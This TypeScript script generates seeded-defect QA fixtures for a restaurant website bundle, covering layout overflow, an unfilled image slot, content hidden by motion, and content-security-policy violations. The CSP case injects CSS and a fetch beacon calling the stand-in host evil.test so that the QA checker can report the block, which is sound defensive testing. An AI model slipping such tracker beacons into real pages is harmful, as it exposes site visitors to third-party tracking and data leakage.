/**
 * Writes the SEEDED-DEFECT bundles the QA tests and evidence use (fixtures/qa/bundles/*.json). Each is the `restaurant` corpus site with
 * ONE added section, and is a valid bundle (the contract does not forbid any of these; they are what the QA worker exists to catch):
 *   seeded-overflow     a banner with `min-width: 390px` inside the 24px page gutter: 24px past a 390px phone, 54px past a 360px phone (the real defect: AI pages overflowed 390px by 16-31px)
 *   seeded-unfilled-slot an image slot (`chef-portrait`) whose asset has source.kind "none", while every other slot is bound
 *   seeded-motion       three paragraphs that start at opacity 0 with no script or reduced-motion override (they never show), plus an infinite animation that ignores reduced motion
 *   seeded-csp          css and js that try to load https://evil.test (a background image, a fetch): the CSP blocks both, the page must report them
 *   npx tsx scripts/gen-qa-bundle-fixtures.ts
 */
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import path from "node:path";
import { validateBundle, type Bundle } from "../src/bundle/schema";

const OUT = path.join(process.cwd(), "fixtures", "qa", "bundles");
const base = JSON.parse(readFileSync("fixtures/bundles/valid/restaurant.json", "utf8")).bundle as Bundle;
const IMG = "https://res.cloudinary.com/luran-test/image/upload/v1/qa-slot.png";

const withSection = (b: Bundle, id: string, html: string, css = "", js = "", assets: Bundle["assets"] = b.assets): Bundle => ({
  ...b,
  css: b.css + css,
  js: b.js + js,
  assets,
  pages: b.pages.map((p, i) => (i === 0 ? { ...p, sections: [...p.sections.slice(0, 2), { id, html }, ...p.sections.slice(2)] } : p)),
});
const bound = (b: Bundle) => b.assets.map((a) => ({ ...a, source: { kind: "upload" as const, ref: IMG } }));

const cases: Record<string, { description: string; bundle: Bundle }> = {
  "seeded-overflow": {
    description: "Restaurant corpus site plus a promo banner with min-width 390px inside the 24px page gutter: the page scrolls sideways on a 390px phone (by 24px) and a 360px phone (by 54px). Seeded defect for QA_OVERFLOW_X.",
    bundle: withSection(
      { ...base, assets: bound(base) },
      "promo",
      '<div class="wrap"><div class="promo-banner"><h2>Sunday lunch special</h2><p>Jollof, grilled chicken and plantain for two. Ask at the counter.</p></div></div>',
      "\n.promo-banner{min-width:390px;background:var(--gold);padding:24px;border-radius:16px}",
    ),
  },
  "seeded-unfilled-slot": {
    description: "Restaurant corpus site with every slot bound to an image except chef-portrait (source.kind none). Seeded defect for QA_UNFILLED_IMAGE_SLOT.",
    bundle: withSection(
      { ...base, assets: bound(base) },
      "chef",
      '<div class="wrap"><div class="chef-card"><img data-slot="chef-portrait" alt="Mama Nkechi in her kitchen"><p>Meet Mama Nkechi, who has cooked every recipe on this menu.</p></div></div>',
      "\n.chef-card img{display:block;width:100%;max-width:320px;height:auto;border-radius:16px}",
      "",
      [...bound(base), { slot: "chef-portrait", alt: "Mama Nkechi in her kitchen", source: { kind: "none" as const } }],
    ),
  },
  "seeded-csp": {
    description: "Restaurant corpus site whose css loads a background image from https://evil.test and whose js fetches https://evil.test/beacon. The CSP blocks both; QA must report QA_CSP_VIOLATION. Seeded defect.",
    bundle: withSection(
      { ...base, assets: bound(base) },
      "tracker",
      '<div class="wrap"><p class="tracker">Thank you for visiting.</p></div>',
      '\n.tracker{background-image:url("https://evil.test/pixel.png");background-repeat:no-repeat}',
      '\n(function(){try{fetch("https://evil.test/beacon?x=1").catch(function(){});}catch(e){}})();',
    ),
  },
  "seeded-motion": {
    description: "Restaurant corpus site plus three paragraphs that start at opacity 0 with no script and no reduced-motion override (they never show), and an infinite animation that ignores prefers-reduced-motion. Seeded defects for QA_MOTION_HIDES_CONTENT (error from three blocks) and QA_MOTION_IGNORES_REDUCED (warning).",
    bundle: withSection(
      { ...base, assets: bound(base) },
      "motion",
      '<div class="wrap"><div class="ambient" aria-hidden="true"></div><p class="rv">Our story begins in a small kitchen in Enugu.</p><p class="rv">Every stew is cooked slowly, the way our mothers did.</p><p class="rv">Come hungry and leave with a full heart.</p></div>',
      "\n.rv{opacity:0;transform:translateY(24px)}\n.ambient{width:40px;height:40px;background:var(--gold);animation:spin 8s linear infinite}\n@keyframes spin{to{transform:rotate(360deg)}}",
    ),
  },
};

mkdirSync(OUT, { recursive: true });
for (const [name, c] of Object.entries(cases)) {
  const v = validateBundle(c.bundle);
  if (!v.ok) throw new Error(`${name} is not a valid bundle: ${JSON.stringify(v.errors.slice(0, 3))}`);
  writeFileSync(path.join(OUT, `${name}.json`), JSON.stringify(c, null, 2) + "\n");
  console.log("wrote", name);
}
